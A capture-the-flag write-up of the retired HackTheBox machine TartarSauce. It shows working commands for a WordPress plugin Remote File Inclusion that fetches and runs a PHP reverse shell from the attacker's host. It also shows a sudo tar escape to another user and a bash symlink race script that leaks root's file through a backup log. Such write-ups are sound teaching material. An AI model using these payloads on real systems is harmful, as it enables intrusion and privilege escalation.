# HTB: TartarSauce — Writeup

**Target:** `10.129.1.185`
**Difficulty:** Medium
**OS:** Linux (Ubuntu 16.04)
**Attacker shell prompt:** `┌──(iamwhoiam㉿stp369)-[~/TartarSauce]` / `└─$`

![Machine info](images/01-machine-info.png)

## Summary

TartarSauce is a medium Linux box that chains a WordPress plugin Remote File Inclusion (RFI) bug into a `www-data` shell, pivots to a restricted `onuma` shell using an unusual `sudo tar --checkpoint-action=exec` entry, and finishes with a classic TOCTOU (time-of-check/time-of-use) race against a root-run backup script that tars up the webroot.

## 1. Reconnaissance

### Nmap

```
┌──(iamwhoiam㉿stp369)-[~/TartarSauce]
└─$ nmap -sV -sC -T4 10.129.1.185
```

![Nmap scan](images/02-nmap.png)

```
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-server-header: Apache/2.4.18 (Ubuntu)
| http-robots.txt: 5 disallowed entries
| /webservices/tar/tar/source/
| /webservices/monstra-3.0.4/ /webservices/easy-file-uploader/
|_/webservices/developmental/ /webservices/phpmyadmin/
|_http-title: Landing Page
```

Only HTTP is open. `robots.txt` already leaks several interesting subpaths under `/webservices/`.

### Directory brute-force

```
┌──(iamwhoiam㉿stp369)-[~/TartarSauce]
└─$ gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x txt,php,html -u http://10.129.1.185
```

![Gobuster on webroot](images/03-gobuster-root.png)

```
index.html           (Status: 200) [Size: 10766]
robots.txt           (Status: 200) [Size: 208]
webservices          (Status: 301) [Size: 318] [--> http://10.129.1.185/webservices/]
```

```
┌──(iamwhoiam㉿stp369)-[~/TartarSauce]
└─$ gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x txt,php,html -u http://10.129.1.185/webservices
```

![Gobuster on /webservices](images/04-gobuster-webservices.png)

```
wp                   (Status: 301) [Size: 321] [--> http://10.129.1.185/webservices/wp/]
```

A WordPress install at `/webservices/wp/`.

![WordPress test blog](images/05-wp-test-blog.png)

### Fingerprinting the vulnerable plugin

```
┌──(iamwhoiam㉿stp369)-[~/TartarSauce]
└─$ curl http://10.129.1.185/webservices/wp/wp-content/plugins/gwolle-gb/readme.txt
```

The readme identifies the **Gwolle Guestbook** plugin, version `2.3.10` (deliberately misreported — the changelog itself notes the version bump was only *"to trick wpscan"*, with the underlying code matching the vulnerable `1.5.3` branch). Gwolle Guestbook ≤ 1.5.3 is vulnerable to an unauthenticated Remote File Inclusion in `frontend/captcha/ajaxresponse.php` via the `abspath` parameter.

## 2. Gaining a Foothold

### Staging a PHP reverse shell

```
┌──(iamwhoiam㉿stp369)-[~/TartarSauce]
└─$ nano php-reverse-shell.php
```

![Editing the reverse shell](images/06-php-reverse-shell.png)

Set the connect-back parameters:

```php
$ip = '10.10.14.203';  // attacker IP
$port = 369;
```

Hosted it locally:

```
┌──(iamwhoiam㉿stp369)-[~/TartarSauce]
└─$ python3 -m http.server 8000
```

### Triggering the RFI

```
┌──(iamwhoiam㉿stp369)-[~/TartarSauce]
└─$ curl http://10.129.1.185/webservices/wp/wp-content/plugins/gwolle-gb/frontend/captcha/ajaxresponse.php?abspath=http://10.10.14.203/
```

![Triggering the RFI](images/07-rfi-trigger.png)

The vulnerable endpoint includes `$abspath . 'frontend/captcha/ajaxresponse.php'` from the attacker-controlled host, so it fetches and executes `php-reverse-shell.php` straight off the attacker's Python web server.

### Catching the shell

```
┌──(iamwhoiam㉿stp369)-[~/TartarSauce]
└─$ sudo rlwrap nc -lvnp 369
```

![Catching the shell](images/08-nc-catch.png)

```
connect to [10.10.14.203] from (UNKNOWN) [10.129.1.185] 57626
Linux TartarSauce 4.15.0-041500-generic #201802011154 SMP Thu Feb 1 12:05:23 UTC 2018 i686 athlon i686 GNU/Linux
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Stabilized the shell:

```
$ python3 -c 'import pty; pty.spawn("/bin/bash")'
www-data@TartarSauce:/$ ^Z
┌──(iamwhoiam㉿stp369)-[~/TartarSauce]
└─$ stty raw -echo; fg
www-data@TartarSauce:/$ export TERM=xterm
```

Landed as `www-data`.

### Pivoting to `onuma` via sudo

A `sudo -l`-style enumeration (run earlier in the session) showed `www-data` could run `tar` as `onuma` without a password. `tar`'s `--checkpoint-action=exec` flag runs an arbitrary command mid-archive, which is a well-known GTFOBins-style privilege pivot:

```
www-data@TartarSauce:/$ sudo -u onuma tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/bash
```

![Pivot to onuma and grab the user flag](images/09-onuma-shell-userflag.png)

```
onuma@TartarSauce:/$ cd ~
onuma@TartarSauce:~$ ls
shadow_bkp  user.txt
onuma@TartarSauce:~$ cat user.txt
a6de77be899b7f5687d2e8691ef8aa86
```

### User flag

```
a6de77be899b7f5687d2e8691ef8aa86
```

## 3. Privilege Escalation — Backup Script Race Condition

Enumeration of `onuma`'s home directory and cron jobs revealed a root-run backup script that periodically `tar`s up `/var/www/html` into `/var/tmp` as a randomly/hash-named hidden file, then runs an integrity check against it (the cleartext error log at `/var/backups/onuma_backup_error.txt` confirms this). Because the archive is extracted, modified and repacked with root privileges on a predictable path, this is a textbook TOCTOU race: whoever can swap the archive's contents *while root is about to re-read it* can plant a symlink that root's tooling will later dereference.

### The watcher/race script

```
┌──(iamwhoiam㉿stp369)-[~/TartarSauce]
└─$ nano .b.sh
```

![Writing the race-condition script](images/10-bsh-script.png)

```bash
#!/bin/bash

# work out of shm
cd /dev/shm

# set both start and cur equal to any backup file if it's there
start=$(find /var/tmp -maxdepth 1 -type f -name ".*")
cur=$(find /var/tmp -maxdepth 1 -type f -name ".*")

# loop until there's a change in cur
echo "Waiting for archive filename to change..."
while [ "$start" == "$cur" -o "$cur" == "" ] ; do
    sleep 10;
    cur=$(find /var/tmp -maxdepth 1 -type f -name ".*");
done

# Grab a copy of the archive
echo "File changed... copying here"
cp $cur .

# get filename
fn=$(echo $cur | cut -d'/' -f4)

# extract archive
tar -zxf $fn

# remove robots.txt and replace it with link to root.txt
rm var/www/html/robots.txt
ln -s /root/root.txt var/www/html/robots.txt

# remove old archive
rm $fn

# create new archive
tar czf $fn var

# put it back, and clean up
mv $fn $cur
rm $fn
rm -rf var

# wait for results
echo "Waiting for new logs..."
tail -f /var/backups/onuma_backup_error.txt
```

The idea: wait for the next backup archive to land in `/var/tmp`, swap out the webroot's `robots.txt` for a symlink pointing at `/root/root.txt`, repack, and drop it back in place before root's integrity-check step runs — at which point the check (which diffs/cats the archive contents) ends up reading `/root/root.txt` through the symlink and writes the result into the world-readable log file.

### Delivering and running it on the target

```
┌──(iamwhoiam㉿stp369)-[~/TartarSauce]
└─$ python3 -m http.server 8000
```

![Serving the script](images/11-http-server.png)

```
onuma@TartarSauce:/tmp$ wget http://10.10.14.203:8000/.b.sh
onuma@TartarSauce:/tmp$ chmod +x .b.sh
onuma@TartarSauce:/tmp$ ./.b.sh
```

![Fetching, chmod +x, and running the script](images/12-wget-target.png)

### Winning the race

```
Waiting for archive filename to change...
File changed... copying here
Waiting for new logs...
```

![Race output and leaked flag in the integrity log](images/13-race-output.png)

```
------------------------------------------------------------------------
Integrity Check Error in backup last ran :  Fri Jan  1 23:17:52 EST 2027
------------------------------------------------------------------------
/var/tmp/.f9646ca8a36c9a47213f39f2743b5c11ff98bde8
diff -r /var/www/html/robots.txt /var/tmp/check/var/www/html/robots.txt
1,7c1
< User-agent: *
< Disallow: /webservices/tar/tar/source/
< Disallow: /webservices/monstra-3.0.4/
< Disallow: /webservices/easy-file-uploader/
< Disallow: /webservices/developmental/
< Disallow: /webservices/phpmyadmin/
<
---
> db447af11f1642be429bde53468cead5
```

Root's integrity checker diffed the real `robots.txt` against the symlinked one from the repacked archive — and the right-hand side of that diff **is the contents of `/root/root.txt`**, leaked straight into the log file our own shell could already read.

A permission error on one file under `monstra-3.0.4/public/uploads/` caused `tar` to bail partway through re-packing on this run, but the swapped symlink was already in place by the time root's check step read it, so the race still paid off.

### Root flag

```
db447af11f1642be429bde53468cead5
```

![Machine solved](images/14-solved.png)

## 4. Takeaways

- **Outdated WordPress plugins** remain one of the most common initial-access vectors on CTF-style boxes — version numbers in plugin metadata can't always be trusted (this plugin's changelog literally admits to faking its version string), so check behavior/CVEs rather than the declared version alone.
- **`sudo` rules scoped to specific binaries** (`tar`, `find`, `vim`, etc. run as another user) should always be checked against GTFOBins — `tar`'s `--checkpoint-action=exec` is a long-standing, well-documented escape hatch.
- **Root-run scripts that operate on attacker-writable paths** (here, a world-writable `/var/tmp` drop location for a backup archive) create a TOCTOU race: anything extracted, modified, and trusted again without integrity verification *before* root acts on it can be hijacked with a symlink swap.
- **Verbose error/log files** (`onuma_backup_error.txt`) that a lower-privileged user can read are often an unintended side-channel — here it became the actual flag-exfiltration path.

## Tools Used

- `nmap`
- `gobuster`
- a PHP reverse shell (`php-reverse-shell.php`)
- `curl` / `wget`
- `sudo tar --checkpoint-action` (GTFOBins technique)
- a custom bash race-condition watcher script (`.b.sh`)

---
*Writeup based on a lab exercise against a retired HackTheBox machine. IP addresses and flag hashes shown are specific to this lab instance.*
